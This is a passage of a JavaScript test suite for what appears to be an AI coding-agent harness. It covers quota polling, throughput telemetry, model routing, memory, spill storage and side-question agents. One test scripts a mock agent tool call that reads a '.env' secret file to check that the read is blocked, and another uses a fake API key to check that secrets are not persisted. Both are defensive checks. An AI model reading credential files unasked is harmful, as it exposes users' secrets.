  assert.equal(codexCall[1]["ChatGPT-Account-Id"], "acct_123");
  assert.equal(codexCall[1].Authorization, `Bearer ${codexJwt}`);
  const kimiCall = calls.find(([u]) => u.includes("api.kimi.com"));
  assert.ok(kimiCall);
  assert.equal(kimiCall[1].Authorization, "Bearer kimi-access-token");

  const snap1 = poller.allSnapshots();
  assert.deepEqual(snap1.map(r => [r.provider, r.window, r.remaining]).sort(), [
    ["kimi-coding", "5h", 0.6],
    ["openai-codex", "5h", 0.8],
  ]);

  // Disable openai-codex -> pruned from allSnapshots immediately.
  await poller.refresh(ctx, { config: { quotaProviders: { "openai-codex": false } }, force: false });
  assert.deepEqual(poller.allSnapshots().map(r => r.provider), ["kimi-coding"]);

  // Simulate 429 on kimi-coding: preserves last snapshot and honors Retry-After even on force.
  const baseNow = Date.now();
  t.mock.timers.enable({ apis: ["Date"], now: baseNow + 60_000 });
  kimiStatus = 429;
  await poller.refresh(ctx, { config: { quotaProviders: { "openai-codex": false } }, force: true });
  assert.equal(kimiCalls, 2);
  assert.deepEqual(poller.allSnapshots().map(r => [r.provider, r.remaining]), [["kimi-coding", 0.6]]);

  t.mock.timers.tick(30_000);
  await poller.refresh(ctx, { config: { quotaProviders: { "openai-codex": false } }, force: true });
  assert.equal(kimiCalls, 2);
  poller.dispose();
});

test("TPS uses provider output as integer, excludes TTFT, smooths across turns and stays available", t => {
  const {ctx,pi} = harness(t);
  const tracker = new TelemetryTracker();
  t.mock.timers.enable({apis:["Date"],now:100});

  // 1. Rounding & minimum-1 clamp, ignores extension statuses
  tracker.onMessageStart("assistant");
  t.mock.timers.tick(1000);
  tracker.onMessageUpdate({output:32});
  assert.equal(tracker.snapshot(pi,ctx).tps,32);

  // Very low throughput clamps to 1
  tracker.onMessageStart("assistant");
  t.mock.timers.tick(10_000);
  tracker.onMessageUpdate({output:4});
  tracker.onMessageEnd({role:"assistant", usage:{output:4}}, ctx);
  const tinyCtx = { ...ctx, model: { provider: "slow", id: "tiny" } };
  const slowTracker = new TelemetryTracker();
  slowTracker.onMessageStart("assistant", { provider: "slow", model: "tiny" });
  t.mock.timers.tick(10_000);
  slowTracker.onMessageEnd({role:"assistant", provider:"slow", model:"tiny", usage:{output:4}}, tinyCtx);
  assert.equal(slowTracker.snapshot(pi,tinyCtx).tps,1);

  // 61.5 rounds to 62
  const roundTracker = new TelemetryTracker();
  const roundCtx = { ...ctx, model: { provider: "test", id: "rounder" } };
  roundTracker.onMessageStart("assistant", { provider: "test", model: "rounder" });
  roundTracker.onMessageUpdate({}, { type: "text_start" }, { provider: "test", model: "rounder" });
  t.mock.timers.tick(500);
  roundTracker.onMessageUpdate({}, { type: "text_delta", delta: "a" }, { provider: "test", model: "rounder" });
  t.mock.timers.tick(1500);
  roundTracker.onMessageEnd({role:"assistant", provider:"test", model:"rounder", usage:{output:123}}, roundCtx);
  assert.equal(roundTracker.snapshot(pi,roundCtx).tps,62);

  // 2. Continuity across next stream, error turn, empty/aborted turn, and session_tree
  roundTracker.onMessageStart("assistant", { provider: "test", model: "rounder" });
  assert.equal(roundTracker.snapshot(pi,roundCtx).tps,62);
  roundTracker.onMessageEnd({role:"assistant", provider:"test", model:"rounder", stopReason:"error", usage:{output:999}}, roundCtx);
  assert.equal(roundTracker.snapshot(pi,roundCtx).tps,62);
  roundTracker.onMessageStart("assistant", { provider: "test", model: "rounder" });
  roundTracker.onMessageEnd({role:"assistant", provider:"test", model:"rounder", stopReason:"aborted", usage:{output:0}}, roundCtx);
  assert.equal(roundTracker.snapshot(pi,roundCtx).tps,62);
  roundTracker.onSessionStart(roundCtx, { preserveTps: true });
  assert.equal(roundTracker.snapshot(pi,roundCtx).tps,62);

  // 3. TTFT exclusion: long prefill wait before first text_start/text_delta is excluded
  const ttftTracker = new TelemetryTracker();
  const ttftCtx = { ...ctx, model: { provider: "p", id: "ttft" } };
  ttftTracker.onTurnStart();
  ttftTracker.onMessageStart("assistant", { provider: "p", model: "ttft" });
  t.mock.timers.tick(5000); // prefill / TTFT wait
  ttftTracker.onMessageUpdate({}, { type: "text_start" }, { provider: "p", model: "ttft" });
  t.mock.timers.tick(400);
  ttftTracker.onMessageUpdate({}, { type: "text_delta", delta: "hi " }, { provider: "p", model: "ttft" });
  t.mock.timers.tick(600);
  ttftTracker.onMessageUpdate({}, { type: "text_delta", delta: "there" }, { provider: "p", model: "ttft" });
  ttftTracker.onMessageEnd({role:"assistant", provider:"p", model:"ttft", usage:{output:80}}, ttftCtx);
  assert.equal(ttftTracker.snapshot(pi,ttftCtx).tps,80);

  // 4. Anthropic frozen initial usage.output never decays mid-stream
  const anthTracker = new TelemetryTracker();
  const anthCtx = { ...ctx, model: { provider: "anthropic", id: "claude" } };
  anthTracker.onMessageStart("assistant", { provider: "anthropic", model: "claude", usage: { output: 3 } });
  t.mock.timers.tick(2000);
  anthTracker.onMessageUpdate({ output: 3 }, { type: "text_start" }, { provider: "anthropic", model: "claude" });
  t.mock.timers.tick(2000);
  anthTracker.onMessageUpdate({ output: 3 }, { type: "text_delta", delta: "x" }, { provider: "anthropic", model: "claude" });
  assert.equal(anthTracker.snapshot(pi,anthCtx).tps,undefined);
  t.mock.timers.tick(1000);
  anthTracker.onMessageUpdate({ output: 3 }, { type: "text_delta", delta: "y" }, { provider: "anthropic", model: "claude" });
  anthTracker.onMessageEnd({role:"assistant", provider:"anthropic", model:"claude", usage:{output:150}}, anthCtx);
  assert.equal(anthTracker.snapshot(pi,anthCtx).tps,50);

  // 5. Hidden/redacted reasoning uses streamStartMs; streamed thinking excludes TTFT
  const reasonTracker = new TelemetryTracker();
  const reasonCtx = { ...ctx, model: { provider: "openai", id: "o-reason" } };
  reasonTracker.onMessageStart("assistant", { provider: "openai", model: "o-reason" });
  t.mock.timers.tick(4000);
  reasonTracker.onMessageUpdate({}, { type: "text_start" }, { provider: "openai", model: "o-reason" });
  t.mock.timers.tick(250);
  reasonTracker.onMessageUpdate({}, { type: "text_delta", delta: "done" }, { provider: "openai", model: "o-reason" });
  t.mock.timers.tick(250);
  reasonTracker.onMessageUpdate({}, { type: "text_delta", delta: "!" }, { provider: "openai", model: "o-reason" });
  reasonTracker.onMessageEnd({role:"assistant", provider:"openai", model:"o-reason", usage:{output:200, reasoning:160}}, reasonCtx);
  // 200 tokens over 4.5s stream duration = 44.44 -> 44 tok/s (not 400 tok/s over 0.5s visible text)
  assert.equal(reasonTracker.snapshot(pi,reasonCtx).tps,44);

  const visReasonTracker = new TelemetryTracker();
  const visReasonCtx = { ...ctx, model: { provider: "openai", id: "o-vis" } };
  visReasonTracker.onMessageStart("assistant", { provider: "openai", model: "o-vis" });
  t.mock.timers.tick(3000); // TTFT
  visReasonTracker.onMessageUpdate({}, { type: "thinking_start" }, { provider: "openai", model: "o-vis" });
  t.mock.timers.tick(500);
  visReasonTracker.onMessageUpdate({}, { type: "thinking_delta", delta: "hmm" }, { provider: "openai", model: "o-vis" });
  t.mock.timers.tick(500);
  visReasonTracker.onMessageUpdate({}, { type: "text_delta", delta: "ok" }, { provider: "openai", model: "o-vis" });
  visReasonTracker.onMessageEnd({role:"assistant", provider:"openai", model:"o-vis", usage:{output:100, reasoning:60}}, visReasonCtx);
  // 100 tokens over 1.0s decode window (TTFT excluded) = 100 tok/s
  assert.equal(visReasonTracker.snapshot(pi,visReasonCtx).tps,100);

  // 6. Incremental streaming usage (Gemini-like) computes smooth live sliding-window TPS
  const liveTracker = new TelemetryTracker();
  const liveCtx = { ...ctx, model: { provider: "google", id: "gemini" } };
  liveTracker.onMessageStart("assistant", { provider: "google", model: "gemini" });
  t.mock.timers.tick(3000); // TTFT
  liveTracker.onMessageUpdate({ output: 10 }, { type: "text_delta", delta: "a" }, { provider: "google", model: "gemini" });
  t.mock.timers.tick(500);
  liveTracker.onMessageUpdate({ output: 40 }, { type: "text_delta", delta: "b" }, { provider: "google", model: "gemini" });
  assert.equal(liveTracker.snapshot(pi,liveCtx).tps,60); // (40-10)/0.5s
  t.mock.timers.tick(500);
  liveTracker.onMessageUpdate({ output: 80 }, { type: "text_delta", delta: "c" }, { provider: "google", model: "gemini" });
  // windowTps = (80-10)/1.0s = 70; EMA = 60*0.7 + 70*0.3 = 63
  assert.equal(liveTracker.snapshot(pi,liveCtx).tps,63);

  // 7. Single-chunk burst protection, non-streaming fallback, and promotion
  const stabTracker = new TelemetryTracker();
  const stabCtx = { ...ctx, model: { provider: "p", id: "stable" } };
  // Non-streaming fallback uses turnStartMs when message_start and message_end happen in same tick
  stabTracker.onTurnStart();
  t.mock.timers.tick(2000);
  stabTracker.onMessageStart("assistant", { provider: "p", model: "stable" });
  stabTracker.onMessageEnd({role:"assistant", provider:"p", model:"stable", usage:{output:40}}, stabCtx);
  assert.equal(stabTracker.snapshot(pi,stabCtx).tps,20); // low-confidence seed

  // Promote to high-confidence clean decode (alpha = 0.8)
  stabTracker.onMessageStart("assistant", { provider: "p", model: "stable" });
  stabTracker.onMessageUpdate({}, { type: "text_start" }, { provider: "p", model: "stable" });
  t.mock.timers.tick(500);
  stabTracker.onMessageUpdate({}, { type: "text_delta", delta: "a" }, { provider: "p", model: "stable" });
  t.mock.timers.tick(500);
  stabTracker.onMessageEnd({role:"assistant", provider:"p", model:"stable", usage:{output:100}}, stabCtx);
  // 20*0.2 + 100*0.8 = 84
  assert.equal(stabTracker.snapshot(pi,stabCtx).tps,84);

  // Single-chunk burst (< 500ms, 1 delta) does not pollute high-confidence EMA
  stabTracker.onMessageStart("assistant", { provider: "p", model: "stable" });
  t.mock.timers.tick(200);
  stabTracker.onMessageUpdate({}, { type: "text_delta", delta: "burst" }, { provider: "p", model: "stable" });
  stabTracker.onMessageEnd({role:"assistant", provider:"p", model:"stable", usage:{output:500}}, stabCtx);
  assert.equal(stabTracker.snapshot(pi,stabCtx).tps,84);

  // 8. Cross-turn EWMA dampens tiny outlier turn and converges on sustained change
  stabTracker.onMessageStart("assistant", { provider: "p", model: "stable" });
  stabTracker.onMessageUpdate({}, { type: "text_start" }, { provider: "p", model: "stable" });
  t.mock.timers.tick(250);
  stabTracker.onMessageUpdate({}, { type: "text_delta", delta: "a" }, { provider: "p", model: "stable" });
  t.mock.timers.tick(250);
  stabTracker.onMessageEnd({role:"assistant", provider:"p", model:"stable", usage:{output:5}}, stabCtx);
  const afterTinyOutlier = stabTracker.snapshot(pi,stabCtx).tps;
  assert.ok(afterTinyOutlier > 70 && afterTinyOutlier < 84, `expected dampened outlier, got ${afterTinyOutlier}`);

  for (let i = 0; i < 6; i++) {
    stabTracker.onMessageStart("assistant", { provider: "p", model: "stable" });
    stabTracker.onMessageUpdate({}, { type: "text_start" }, { provider: "p", model: "stable" });
    t.mock.timers.tick(1000);
    stabTracker.onMessageUpdate({}, { type: "text_delta", delta: "a" }, { provider: "p", model: "stable" });
    t.mock.timers.tick(1000);
    stabTracker.onMessageEnd({role:"assistant", provider:"p", model:"stable", usage:{output:100}}, stabCtx);
  }
  const converged = stabTracker.snapshot(pi,stabCtx).tps;
  assert.ok(converged >= 48 && converged <= 54, `expected convergence near 50, got ${converged}`);

  // 9. Per-model isolation on model_select and routed Orchestrator messages
  const isoTracker = new TelemetryTracker();
  const modelA = { provider: "provA", id: "m1" };
  const modelB = { provider: "provB", id: "m2" };
  const msgA = { provider: "provA", model: "m1" };
  const msgB = { provider: "provB", model: "m2" };
  const ctxA = { ...ctx, model: modelA };
  const ctxB = { ...ctx, model: modelB };
  isoTracker.onMessageStart("assistant", msgA);
  isoTracker.onMessageUpdate({}, { type: "text_start" }, msgA);
  t.mock.timers.tick(500);
  isoTracker.onMessageUpdate({}, { type: "text_delta", delta: "a" }, msgA);
  t.mock.timers.tick(500);
  isoTracker.onMessageEnd({ role: "assistant", ...msgA, usage: { output: 90 } }, ctxA);
  assert.equal(isoTracker.snapshot(pi, ctxA).tps, 90);

  isoTracker.onModelSelect(ctxB);
  assert.equal(isoTracker.snapshot(pi, ctxB).tps, undefined);
  isoTracker.onModelSelect(ctxA);
  assert.equal(isoTracker.snapshot(pi, ctxA).tps, 90);

  // Orchestrator virtual model routes to physical model keys
  const orchCtx = { ...ctx, model: { provider: "pi-harness", id: "orchestrator", api: "pi-virtual" } };
  isoTracker.onMessageStart("assistant", msgB);
  isoTracker.onMessageUpdate({}, { type: "text_start" }, msgB);
  t.mock.timers.tick(500);
  isoTracker.onMessageUpdate({}, { type: "text_delta", delta: "b" }, msgB);
  t.mock.timers.tick(500);
  isoTracker.onMessageEnd({ role: "assistant", ...msgB, usage: { output: 45 } }, orchCtx);
  assert.equal(isoTracker.snapshot(pi, orchCtx).tps, 45);
  isoTracker.onMessageStart("assistant", msgA);
  assert.equal(isoTracker.snapshot(pi, orchCtx).tps, 90);
});

test("orchestrator default is restored on empty session_start even when enabledModels is non-empty", async t => {
  const { pi, ctx, events, entries } = harness(t);
  const { installOrchestrator } = await import("../src/harness/model-routing.ts");
  const phys = { provider: "fixture", id: "main", api: "openai", reasoning: true, contextWindow: 128000, cost: { input: 0, output: 0 } };
  const orch = { provider: "pi-harness", id: "orchestrator", api: "pi-virtual", reasoning: false, contextWindow: 128000, cost: { input: 0, output: 0 } };
  let selectedModel = phys;
  let activeTools = ["read"];
  pi.getSettings = () => ({ defaultProvider: "pi-harness", defaultModel: "orchestrator" });
  pi.getActiveTools = () => [...activeTools];
  pi.setActiveTools = next => { activeTools = [...next]; };
  pi.setModel = async m => { selectedModel = m; return true; };
  ctx.model = phys;
  ctx.scopedModels = [{ model: phys }];
  ctx.modelRegistry = {
    getAvailable: () => [phys, orch],
    find: (p, id) => [phys, orch].find(m => m.provider === p && m.id === id),
  };

  installOrchestrator(pi, { mode: "roles", roles: { plan: "fixture/main", executor: "fixture/main" }, efforts: {}, side: false, title: false, maxCalls: 0 });
  await events.session_start({}, ctx);
  assert.equal(selectedModel.provider, "pi-harness");
  assert.equal(selectedModel.id, "orchestrator");
  assert.ok(activeTools.includes("switch_mode"));

  // Existing session with message entries must keep its recorded model
  selectedModel = phys;
  ctx.model = phys;
  entries.push({ id: "m1", type: "message", message: { role: "user", content: "hi" } });
  await events.session_start({}, ctx);
  assert.equal(selectedModel.provider, "fixture");
  assert.equal(selectedModel.id, "main");
});

test("todo tool replaces full checklist with statuses and adds prompt guideline", async t => {
  const { installTools } = await import("../src/harness/tools.ts");
  const { ctx, pi, events, tools, notifications } = harness(t);
  await installTools(pi, { ask: false, todo: true });
  const opts = { promptGuidelines: [] };
  events.before_agent_start({ systemPromptOptions: opts });
  assert.ok(opts.promptGuidelines.some(g => g.includes("todo")));

  const r1 = await tools.todo.execute("t1", {
    todos: [
      { content: "Inspect code", status: "completed" },
      { content: "Implement fix", status: "in_progress" },
      { content: "Run tests", status: "pending" },
    ],
  }, undefined, undefined, ctx);
  assert.equal(r1.details.todos.length, 3);
  assert.equal(r1.details.todos[0].status, "completed");
  assert.equal(r1.details.todos[0].done, true);
  assert.equal(r1.details.todos[1].status, "in_progress");
  assert.equal(r1.details.todos[1].done, false);
  assert.ok(notifications.at(-1).startsWith("todo-progress:"));
  const r2 = await tools.todo.execute("t2", { todos: [] }, undefined, undefined, ctx);
  assert.equal(r2.details.todos.length, 0);
});

test("git panel handles non-git single and multi-folder workspaces gently", async t => {
  const { gitPanel } = await import("../src/harness/workspace.ts");
  const { ctx, pi, cwd, agent, dir } = harness(t);
  const second = join(dir, "second");
  mkdirSync(second);
  const run = gitPanel(pi, { files: false, git: true, terminal: false });

  // Single non-git folder returns gentle non-throwing panel
  const single = await run(ctx, "git", "", (en) => en);
  assert.match(single.text, /not a Git repository/i);
  assert.deepEqual(single.rows, []);

  // Multi-folder workspace with non-git folder preserves root and allows git:back
  const { workspaceSuffix } = await import("../src/harness/workspace.ts");
  const ws = join(agent, "pi-desktop-workspaces", `ws${workspaceSuffix(cwd)}`);
  mkdirSync(ws, { recursive: true });
  symlinkSync(cwd, join(ws, "alpha"));
  symlinkSync(second, join(ws, "beta"));
  writeFileSync(join(agent, "pi-desktop.json"), JSON.stringify({
    projects: { [cwd]: {}, [second]: { parent: cwd } },
  }));
  const multiCtx = { ...ctx, cwd: ws };
  const picker = await run(multiCtx, "git", "", (en) => en);
  assert.equal(picker.rows.length, 2);
  assert.ok(picker.rows.every(r => r.detail === "Not a Git repo"));
  const selected = await run(multiCtx, "git:select", "beta", (en) => en);
  assert.equal(selected.root, "beta");
  assert.match(selected.text, /not a Git repository/i);
  const back = await run(multiCtx, "git:back", "", (en) => en);
  assert.equal(back.root, "");
  assert.equal(back.rows.length, 2);
});

test("single-folder aggregate workspace opens Git directly without routing layer", async t => {
  const { gitPanel, workspaceSuffix } = await import("../src/harness/workspace.ts");
  const { ctx, pi, cwd, agent } = harness(t);
  execFileSync("git", ["init", "-q"], { cwd });
  execFileSync("git", ["config", "user.email", "test@example.invalid"], { cwd });
  execFileSync("git", ["config", "user.name", "Test"], { cwd });
  execFileSync("git", ["config", "commit.gpgsign", "false"], { cwd });
  writeFileSync(join(cwd, "README.md"), "hello");
  const ws = join(agent, "pi-desktop-workspaces", `single${workspaceSuffix(cwd)}`);
  mkdirSync(ws, { recursive: true });
  symlinkSync(cwd, join(ws, "only"), process.platform === "win32" ? "junction" : "dir");
  writeFileSync(join(agent, "pi-desktop.json"), JSON.stringify({
    projects: { [cwd]: {} },
  }));
  const singleWsCtx = { ...ctx, cwd: ws };
  const run = gitPanel(pi, { files: false, git: true, terminal: false });
  const initial = await run(singleWsCtx, "git", "", (en) => en);
  assert.ok(initial.git);
  assert.equal(initial.root, "");
  assert.ok(!initial.rows.some(r => r.action === "git:select"));
  const back = await run(singleWsCtx, "git:back", "", (en) => en);
  assert.ok(back.git);
  assert.equal(back.root, "");
});

test("side question executes read-only workspace tools and blocks sensitive paths", async t => {
  const { ctx, pi, cwd, dir } = harness(t);
  writeFileSync(join(cwd, "README.txt"), "project marker 42");
  writeFileSync(join(cwd, ".env"), "SECRET_TOKEN=nope");
  const models = [{ id: "side-m", provider: "fixture", api: "openai", contextWindow: 8192, maxTokens: 4096, cost: { input: 0, output: 0 } }];
  ctx.model = models[0];
  ctx.scopedModels = [];
  let callCount = 0;
  const seenToolOutputs = [];
  ctx.modelRegistry = {
    getAvailable: () => models,
    complete: async (_model, context) => {
      callCount++;
      if (callCount === 1) {
        assert.ok(context.tools?.some(t => t.name === "read_file"));
        return {
          provider: "fixture", model: "side-m", stopReason: "toolUse",
          usage: { input: 1, output: 1, totalTokens: 2 },
          content: [
            { type: "thinking", thinking: "Need to inspect README and verify secret block." },
            { type: "toolCall", id: "c1", name: "read_file", arguments: { path: "README.txt" } },
            { type: "toolCall", id: "c2", name: "read_file", arguments: { path: ".env" } },
          ],
        };
      }
      for (const m of context.messages) {
        if (m.role === "toolResult") seenToolOutputs.push(m);
      }
      return {
        provider: "fixture", model: "side-m", stopReason: "stop",
        usage: { input: 1, output: 1, totalTokens: 2 },
        content: [{ type: "text", text: "README says marker 42" }],
      };
    },
  };
  const opts = parseHarness({ models: { mode: "off", side: true, title: false, roles: { side: "fixture/side-m" } } }).models;
  const run = installModels(pi, opts, { adaptiveBaseDir: join(dir, "unused") });
  const reply = await run(ctx, "side", "what is in README?");
  assert.match(reply, /marker 42/);
  const transcript = JSON.parse(await run(ctx, "transcript", ""));
  assert.equal(transcript.length, 1);
  assert.equal(transcript[0].steps.length, 1);
  assert.equal(transcript[0].steps[0].toolCalls.length, 2);
  assert.equal(transcript[0].steps[0].toolCalls[0].isError, false);
  assert.match(transcript[0].steps[0].toolCalls[0].output, /project marker 42/);
  assert.equal(transcript[0].steps[0].toolCalls[1].isError, true);
  assert.doesNotMatch(JSON.stringify(seenToolOutputs), /SECRET_TOKEN=nope/);
});

test("shared tree-memory mirrors branch notes to project FTS5 and supports project scope", async t => {
  const { SharedProjectMemory } = await import("../src/harness/shared-memory.ts");
  const { ctx, pi, cwd, dir, tools } = harness(t);
  const baseDir = join(dir, "shared-runtime");
  const sessionsDir = join(dir, "sessions");
  mkdirSync(sessionsDir, { recursive: true });
  execFileSync("git", ["init", "-q"], { cwd });
  execFileSync("git", ["config", "user.email", "t@example.invalid"], { cwd });
  execFileSync("git", ["config", "user.name", "Test"], { cwd });
  writeFileSync(join(cwd, "guide.md"), "# Guide\n\nShared memory zircon token documentation.\n");
  execFileSync("git", ["add", "guide.md"], { cwd });
  execFileSync("git", ["commit", "-q", "-m", "add guide"], { cwd });

  const projectMemory = new SharedProjectMemory({ cwd, baseDir, sessionsDir });
  t.after(() => projectMemory.dispose());
  const run = installMemory(pi, false, { projectMemory });

  await run(ctx, "save", "Decision: adopt shared quartz index for branch notes");
  const projOnly = await tools.branch_search.execute("s1", { query: "quartz", scope: "project" }, undefined, undefined, ctx);
  assert.match(projOnly.content[0].text, /\[project:knowledge project:[^\]]+\]/);
  assert.match(projOnly.content[0].text, /quartz/);

  const match = /\[project:knowledge project:([^\]]+)\]/.exec(projOnly.content[0].text);
  assert.ok(match);
  const seg = await tools.branch_read.execute("r1", { id: `project:${match[1]}` }, undefined, undefined, ctx);
  assert.match(seg.content[0].text, /shared quartz index/);

  const allScope = await tools.branch_search.execute("s2", { query: "zircon", scope: "all" }, undefined, undefined, ctx);
  assert.match(allScope.content[0].text, /zircon/);

  const { ProjectHistoryStore } = await import("../src/harness/project-history.ts");
  const historyStore = new ProjectHistoryStore({ cwd, baseDir });
  historyStore.createCommit({
    workspace: cwd,
    reason: "checkpoint",
    changes: [{
      file: join(cwd, "guide.md"),
      before: { content: Buffer.from("# Guide\n\nold unifiedfiletoken\n"), mode: 0o600 },
      after: { content: Buffer.from("# Guide\n\nnew unifiedfiletoken\n"), mode: 0o600 },
    }],
  });
  historyStore.close();
  const fileScope = await tools.branch_search.execute("s3", { query: "unifiedfiletoken", scope: "project" }, undefined, undefined, ctx);
  assert.match(fileScope.content[0].text, /\[project:file project:[^\]]+\]/);
  const fileMatch = /\[project:file project:([^\]]+)\]/.exec(fileScope.content[0].text);
  assert.ok(fileMatch);
  const fileSegment = await tools.branch_read.execute("r2", { id: `project:${fileMatch[1]}` }, undefined, undefined, ctx);
  assert.match(fileSegment.content[0].text, /\+new unifiedfiletoken/);
});

test("spill store offloads oversized tool outputs, paginates via branch_read, and never persists secrets", async t => {
  const { SpillStore, SPILL_THRESHOLD_BYTES, installSpillStore } = await import("../src/harness/spill.ts");
  const { ctx, pi, cwd, dir, events, tools } = harness(t);

  // Inside-workspace baseDir must disable the store safely.
  const unsafe = new SpillStore({ baseDir: join(cwd, "inside-spill"), workspaceCwd: cwd });
  assert.equal(unsafe.enabled, false);
  assert.equal(unsafe.write("bash", "x".repeat(SPILL_THRESHOLD_BYTES + 100)), undefined);

  const store = new SpillStore({ baseDir: join(dir, "spill"), workspaceCwd: cwd });
  assert.equal(store.enabled, true);
  installMemory(pi, false, { spillStore: store });
  installSpillStore(pi, store, "branch_read");

  // Sensitive oversized output must never be written to spill storage.
  const secretPayload = "sk-1234567890abcdef123456 " + "z".repeat(SPILL_THRESHOLD_BYTES + 500);
  const secretRes = await events.tool_result({ toolName: "bash", content: [{ type: "text", text: secretPayload }] });
  assert.equal(secretRes, undefined);

  // Non-sensitive oversized output is spilled and readable in chunks via branch_read.
  const big = "HEAD_MARK_" + "a".repeat(SPILL_THRESHOLD_BYTES) + "_TAIL_MARK";
  const spilled = await events.tool_result({ toolName: "bash", content: [{ type: "text", text: big }] });
  assert.ok(spilled?.content?.[0]?.text);
  assert.match(spilled.content[0].text, /HEAD_MARK_/);
  assert.match(spilled.content[0].text, /_TAIL_MARK/);
  assert.match(spilled.content[0].text, /spill:[a-f0-9-]+/i);

  const idMatch = /(spill:[a-f0-9-]+)/i.exec(spilled.content[0].text);
  assert.ok(idMatch);
  const spillId = idMatch[1];

  // Reading via branch_read itself must NOT re-spill.
  const bypass = await events.tool_result({ toolName: "branch_read", content: [{ type: "text", text: big }] });
  assert.equal(bypass, undefined);

  const page1 = await tools.branch_read.execute("p1", { id: spillId, offset: 0, limit: 20 }, undefined, undefined, ctx);
  assert.match(page1.content[0].text, /characters 0-20/);
  assert.match(page1.content[0].text, /HEAD_MARK_/);
  assert.match(page1.content[0].text, /Continue with offset 20/);

  const pageLast = await tools.branch_read.execute("p2", { id: spillId, offset: big.length - 10, limit: 50 }, undefined, undefined, ctx);
  assert.match(pageLast.content[0].text, /_TAIL_MARK/);
});

test("side question streams activity events over bridge channel and supports abort", async t => {
  const { BRIDGE_EVENT_KEY } = await import("../src/protocol.ts");
  const { ctx, pi, cwd, dir } = harness(t);
  writeFileSync(join(cwd, "note.txt"), "stream parity ok");
  const emitted = [];
  ctx.ui.setStatus = (key, text) => {
    if (key === BRIDGE_EVENT_KEY && text) emitted.push(JSON.parse(text));
  };
  const models = [{ id: "side-s", provider: "fixture", api: "openai", reasoning: true, contextWindow: 8192, maxTokens: 4096, cost: { input: 0, output: 0 } }];
  ctx.model = models[0];
  ctx.scopedModels = [];
  let step = 0;
  ctx.modelRegistry = {
    getAvailable: () => models,
    streamSimple: (_model, _context) => {
      step++;
      const isFirst = step === 1;
      const finalMsg = isFirst
        ? {
            provider: "fixture", model: "side-s", stopReason: "toolUse",
            usage: { input: 1, output: 2, totalTokens: 3 },
            content: [
              { type: "thinking", thinking: "Checking note.txt first." },
              { type: "toolCall", id: "sc1", name: "read_file", arguments: { path: "note.txt" } },
            ],
          }
        : {
            provider: "fixture", model: "side-s", stopReason: "stop",
            usage: { input: 2, output: 3, totalTokens: 5 },
            content: [{ type: "text", text: "note.txt says stream parity ok" }],
          };
      async function* gen() {
        if (isFirst) {
          yield { type: "thinking_start", contentIndex: 0, partial: { content: [] } };
          yield { type: "thinking_delta", contentIndex: 0, delta: "Checking ", partial: { content: [] } };
          yield { type: "thinking_delta", contentIndex: 0, delta: "note.txt first.", partial: { content: [] } };
          yield { type: "thinking_end", contentIndex: 0, content: "Checking note.txt first.", partial: { content: [] } };
          yield { type: "toolcall_start", contentIndex: 1, partial: { content: [{}, { type: "toolCall", id: "sc1", name: "read_file" }] } };
          yield { type: "toolcall_end", contentIndex: 1, toolCall: finalMsg.content[1], partial: finalMsg };
        } else {
          yield { type: "text_start", contentIndex: 0, partial: { content: [] } };
          yield { type: "text_delta", contentIndex: 0, delta: "note.txt says stream parity ok", partial: { content: [] } };
          yield { type: "text_end", contentIndex: 0, content: "note.txt says stream parity ok", partial: { content: [] } };
        }
        yield { type: "done", message: finalMsg };
      }
      const stream = gen();
      stream.result = async () => finalMsg;
      return stream;
    },
  };
  const opts = parseHarness({ models: { mode: "off", side: true, title: false, roles: { side: "fixture/side-s" } } }).models;
  const run = installModels(pi, opts, { adaptiveBaseDir: join(dir, "unused") });
  const reply = await run(ctx, "side", "read note.txt");
  assert.match(reply, /stream parity ok/);
  const types = emitted.filter(e => e.type === "side_event").map(e => e.event.type);
  assert.ok(types.includes("agent_start"));
  assert.ok(types.includes("message_start"));
  assert.ok(types.includes("message_update"));
  assert.ok(types.includes("tool_execution_start"));
  assert.ok(types.includes("tool_execution_end"));
  assert.ok(types.includes("message_end"));
  assert.ok(types.includes("agent_settled"));
  // Verify abort cancels an in-flight streaming side question cleanly.
  ctx.modelRegistry.streamSimple = (_model, _context, callOpts) => {
    async function* gen() {
      await new Promise((_res, rej) => {
        callOpts.signal.addEventListener("abort", () => rej(new Error("aborted")));
      });
    }
    return gen();
  };
  const inflight = run(ctx, "side", "will cancel");
  await new Promise(resolve => setTimeout(resolve, 15));
  await run(ctx, "abort", "");
  await assert.rejects(inflight, /Cancelled/);
});

test("side question preserves assistant api/provider/model/signatures across tool calls and synthesizes after tool limit", async t => {
  const { ctx, pi, cwd, dir } = harness(t);
  writeFileSync(join(cwd, "data.txt"), "replay marker");
  const models = [{ id: "side-r", provider: "fixture", api: "anthropic-messages", reasoning: true, contextWindow: 8192, maxTokens: 4096, cost: { input: 0, output: 0 } }];
  ctx.model = models[0];
  ctx.scopedModels = [];
  const seenStep2Messages = [];
  let step = 0;
  ctx.modelRegistry = {
    getAvailable: () => models,
    streamSimple: (_model, context) => {
      step++;
      if (step === 2) {
        seenStep2Messages.push(...context.messages);
      }
      const isFinal = step === 2;
      const finalMsg = isFinal
        ? {
            role: "assistant",
            api: "anthropic-messages",
            provider: "fixture",
            model: "side-r",
            stopReason: "stop",
            usage: { input: 2, output: 2, totalTokens: 4 },
            content: [{ type: "text", text: "Saw replay marker" }],
          }
        : {
            role: "assistant",
            api: "anthropic-messages",
            provider: "fixture",
            model: "side-r",
            stopReason: "toolUse",
            responseId: "resp-1",
            usage: { input: 1, output: 2, totalTokens: 3 },
            content: [
              { type: "thinking", thinking: "Inspect data.txt", thinkingSignature: "sig-think-1" },
              { type: "toolCall", id: "tc-sig", name: "read_file", arguments: { path: "data.txt" }, thoughtSignature: "sig-tool-1" },
            ],
          };
      async function* gen() {
        yield { type: "done", message: finalMsg };
      }
      const stream = gen();
      stream.result = async () => finalMsg;
      return stream;
    },
  };
  const opts = parseHarness({ models: { mode: "off", side: true, title: false, roles: { side: "fixture/side-r" } } }).models;
  const run = installModels(pi, opts, { adaptiveBaseDir: join(dir, "unused") });
  const reply = await run(ctx, "side", "check data.txt");
  assert.match(reply, /Saw replay marker/);
  const replayed = seenStep2Messages.find(m => m.role === "assistant");
  assert.ok(replayed);
  assert.equal(replayed.api, "anthropic-messages");
  assert.equal(replayed.provider, "fixture");
  assert.equal(replayed.model, "side-r");
  assert.equal(replayed.responseId, "resp-1");
  assert.equal(replayed.content[0].thinkingSignature, "sig-think-1");
  assert.equal(replayed.content[1].thoughtSignature, "sig-tool-1");

  // Exhausting tool steps (8) must trigger a final synthesis call with no tools.
  let loopCalls = 0;
  let lastHadTools = true;
  ctx.modelRegistry.streamSimple = (_model, context) => {
    loopCalls++;
